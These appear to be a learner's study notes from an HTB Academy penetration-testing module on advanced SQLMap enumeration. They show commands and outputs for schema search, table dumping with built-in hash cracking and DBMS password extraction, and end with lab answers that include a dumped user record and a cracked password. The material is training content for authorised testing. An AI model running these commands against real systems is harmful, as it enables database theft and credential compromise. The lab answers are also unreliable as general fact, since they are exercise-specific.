# Advanced Database Enumeration

> HTB Academy – CPTS path | Module: SQLMap Essentials | Section: Advanced Database Enumeration

## 1. Quick Reference: Switches

| Switch | Purpose |
|---|---|
| `--schema` | Dump the **structure** of all tables (columns + types) across all DBs |
| `--search -T <name>` | Search **table names** matching a keyword (LIKE) |
| `--search -C <name>` | Search **column names** matching a keyword (LIKE) |
| `--dump -D <db> -T <table>` | Dump a specific table (triggers **auto hash cracking** if passwords found) |
| `--passwords` | Dump **DBMS user credentials** (not app data — DB engine accounts) |
| `--all --batch` | Run the **entire enumeration process** automatically, no prompts |

## 2. DB Schema Enumeration (`--schema`)

```bash
sqlmap -u "http://www.example.com/?id=1" --schema
```

- Retrieves the **structure of all tables**, across **all databases**, in one go
- Gives a **complete architecture overview**: column names + data types

### Example output

```
Database: master
Table: log
[3 columns]
+--------+--------------+
| Column | Type         |
+--------+--------------+
| date   | datetime     |
| agent  | varchar(512) |
| id     | int(11)      |
+--------+--------------+

Database: owasp10
Table: accounts
[4 columns]
+-------------+---------+
| Column      | Type    |
+-------------+---------+
| cid         | int(11) |
| mysignature | text    |
| password    | text    |
| username    | text    |
+-------------+---------+

Database: testdb
Table: data
[2 columns]
+---------+---------+
| Column  | Type    |
+---------+---------+
| content | blob    |
| id      | int(11) |
+---------+---------+

Database: testdb
Table: users
[3 columns]
+---------+---------------+
| Column  | Type          |
+---------+---------------+
| id      | int(11)       |
| name    | varchar(500)  |
| surname | varchar(1000) |
+---------+---------------+
```

- Useful for **spotting interesting columns** (e.g. `password`, `mysignature`) across every DB at once, without dumping full data yet

## 3. Searching for Data (`--search`)

Use when the structure is **too large to review manually** — search for identifiers by **keyword** (uses `LIKE`).

### Search table names

```bash
sqlmap -u "http://www.example.com/?id=1" --search -T user
```

```
[INFO] searching tables LIKE 'user'
Database: testdb        [1 table]  → users
Database: master        [1 table]  → users
Database: information_schema [1 table] → USER_PRIVILEGES
Database: mysql         [1 table]  → user

do you want to dump found table(s) entries? [Y/n]
```

- SQLMap **offers to dump immediately** after finding matches

### Search column names

```bash
sqlmap -u "http://www.example.com/?id=1" --search -C pass
```

```
columns LIKE 'pass' were found in the following databases:
Database: owasp10  Table: accounts  → password (text)
Database: master   Table: users    → password (varchar(512))
Database: mysql    Table: user     → Password (char(41))
Database: mysql    Table: servers  → Password (char(64))
```

- Great for **quickly locating credential-bearing columns** across the whole instance

## 4. Password Enumeration and Cracking (App Data)

Once a password-bearing table is found (e.g. `master.users`), dump it normally:

```bash
sqlmap -u "http://www.example.com/?id=1" --dump -D master -T users
```

### What happens automatically

1. SQLMap **recognizes password hash formats** in a column (e.g. `password`)
2. Prompts: `do you want to store hashes to a temporary file...? [y/N]`
3. Prompts: `do you want to crack them via a dictionary-based attack? [Y/n/q]`
4. Identifies the **hash algorithm** (e.g. `sha1_generic_passwd`)
5. Asks which **dictionary** to use:
   ```
   [1] default dictionary file '/usr/local/share/sqlmap/data/txt/wordlist.tx_'
   [2] custom dictionary file
   [3] file with list of dictionary files
   ```
6. Optionally asks about **common password suffixes** (slower)
7. Cracks using **multiprocessing** (based on CPU cores)

### Example output

```
[INFO] cracked password '05adrian' for hash '70f361f8a1c9035a1d972a209ec5e8b726d1055e'
[INFO] cracked password '1201Hunt' for hash 'df692aa944eb45737f0b3b3ef906f8372a3834e9'
...
Database: master
Table: users
[32 entries]
| id | cc | name | email | phone | address | birthday | password | occupation |
...
```

- Cracked passwords appear **inline in parentheses** next to the hash, e.g. `9a0f092c8d52eaf3ea423cef8485702ba2b3deb9 (3052)`

### Capabilities

| Fact | Detail |
|---|---|
| Hash types supported | **31 different algorithms** |
| Built-in dictionary | **~1.4 million entries**, compiled from public password leaks |
| Cracking method | **Dictionary-based**, multi-process (uses available CPU cores) |
| Likelihood of success | High for **non-random** passwords |

## 5. DB Users Password Enumeration (`--passwords`)

Different from dumping app table data — this targets **DBMS-level system credentials** (DB engine user accounts, not application users).

```bash
sqlmap -u "http://www.example.com/?id=1" --passwords --batch
```

### Example output

```
[INFO] fetching database users password hashes
[WARNING] something went wrong with full UNION technique (could be because of limitation on retrieved number of entries). Falling back to partial UNION technique
[INFO] retrieved: 'root'
[INFO] retrieved: 'root'
[INFO] retrieved: 'root'
[INFO] retrieved: 'debian-sys-maint'

do you want to store hashes to a temporary file...? [y/N] N
do you want to perform a dictionary-based attack...? [Y/n/q] Y

[INFO] using hash method 'mysql_passwd'
[INFO] using default dictionary
[INFO] starting dictionary-based cracking (mysql_passwd)
[INFO] cracked password 'testpass' for user 'root'

database management system users password hashes:

[*] debian-sys-maint [1]:
    password hash: *6B2C58EABD91C1776DA223B088B601604F898847
[*] root [1]:
    password hash: *00E247AC5F9AF26AE0194B41E1E769DEE1429A29
    clear-text password: testpass
```

- Same dictionary-cracking flow as app-table hashes
- **Noteworthy:** found `root` DB users here — worth checking for **DB-level admin access / lateral movement**

> ⚠️ Note from earlier section still applies: DB `root` ≠ OS `root`. Still very useful for privilege/pivot opportunities within the DBMS, but confirm scope before assuming OS-level impact.

## 6. Full Automated Enumeration (`--all`)

```bash
sqlmap -u "http://www.example.com/?id=1" --all --batch
```

- Runs the **entire enumeration process automatically** — schema, users, passwords, DBs, tables, dumps, everything accessible
- `--batch` avoids all prompts (uses defaults throughout)

> ⚠️ **Caution:**
> - Can run for a **very long time**
> - Retrieves **everything accessible**, not just what's relevant
> - You'll need to **manually sift through output files** afterward to find data of interest

## 7. Key Takeaways

- `--schema` gives a **fast structural map** of the whole instance — good first step before targeted dumping
- `--search -T` / `-C` locates **interesting tables/columns by keyword** across every database, without manual browsing
- SQLMap **auto-detects password hashes** during a dump and offers **dictionary cracking** on the spot
- `--passwords` targets **DBMS-level accounts**, separate from application data — check for **root/admin DB users**
- `--all --batch` is the "**do everything**" switch — powerful but slow and unfocused; better for exhaustive assessments than quick wins
- Workflow logic: **schema/search to find targets → dump to extract + crack → passwords for DB-level accounts → `--all` only if time allows**

## 8. Command Cheat Sheet

```bash
# Full structural overview of every DB/table
sqlmap -u "<URL>" --schema

# Search for tables matching a keyword
sqlmap -u "<URL>" --search -T user

# Search for columns matching a keyword
sqlmap -u "<URL>" --search -C pass

# Dump a table (auto-prompts hash cracking if passwords found)
sqlmap -u "<URL>" --dump -D master -T users

# Dump DBMS user credentials
sqlmap -u "<URL>" --passwords --batch

# Full automated enumeration (slow, no prompts)
sqlmap -u "<URL>" --all --batch
```

## 9. Advanced Enumeration Workflow (Mental Checklist)

1. Run `--schema` for a **bird's-eye view** of structure
2. Run `--search -C pass` (and similar keywords: `user`, `email`, `token`, `secret`) to **spot sensitive columns fast**
3. Dump the **specific tables** that matter — let SQLMap **auto-crack** any hashes found
4. Run `--passwords` separately for **DBMS-level accounts**
5. Only reach for `--all --batch` if you have **time** and want **exhaustive** coverage
6. Review **output files** manually for anything of interest not flagged automatically

## 10. To Revisit / Practice

- [ ] Run `--schema` on a lab target and note which tables look worth targeting
- [ ] Practice `--search -T` and `--search -C` with different keywords (`admin`, `token`, `secret`, `key`)
- [ ] Dump a table with password-like hashes and go through the cracking prompts manually (without `--batch`)
- [ ] Compare built-in dictionary cracking vs supplying a **custom dictionary** (`[2]` option)
- [ ] Run `--passwords` on a lab target and check which DB accounts come back
- [ ] Time a `--all --batch` run on a small lab DB to see the scope of what it pulls
- [ ] Practice navigating the output directory structure after a full `--all` run
  
Question 1
What's the name of the column containing "style" in it's name? (Case #1)
> sqlmap -u "http://154.57.164.66:38841/case1.php?id=1" --search -C style --batch
Answer : PARAMETER_STYLE

Question 2
What's the Kimberly user's password? (Case #1)
> sqlmap -u "http://154.57.164.66:38841/case1.php?id=1" --schema
Database: testdb
Table: users
[9 columns]
+------------+--------------+
| Column     | Type         |
+------------+--------------+
| name       | varchar(512) |
| address    | varchar(512) |
| birthday   | varchar(512) |
| cc         | varchar(512) |
| email      | varchar(512) |
| id         | int(11)      |
| occupation | varchar(512) |
| password   | varchar(512) |
| phone      | varchar(512) |
+------------+--------------+

>  sqlmap -u "http://154.57.164.66:38841/case1.php?id=1" --dump --batch -D testdb -T users

| 6  | 5143241665092174 | KimberlyMWright@gmail.com   | 440-232-3739 | Kimberly Wright   | 3136 Ralph Drive       | June 18 1972      | d642ff0feca378666a8727947482f1a4702deba0 (Enizoom1609)      | Electrologist   

Answer : Enizoom1609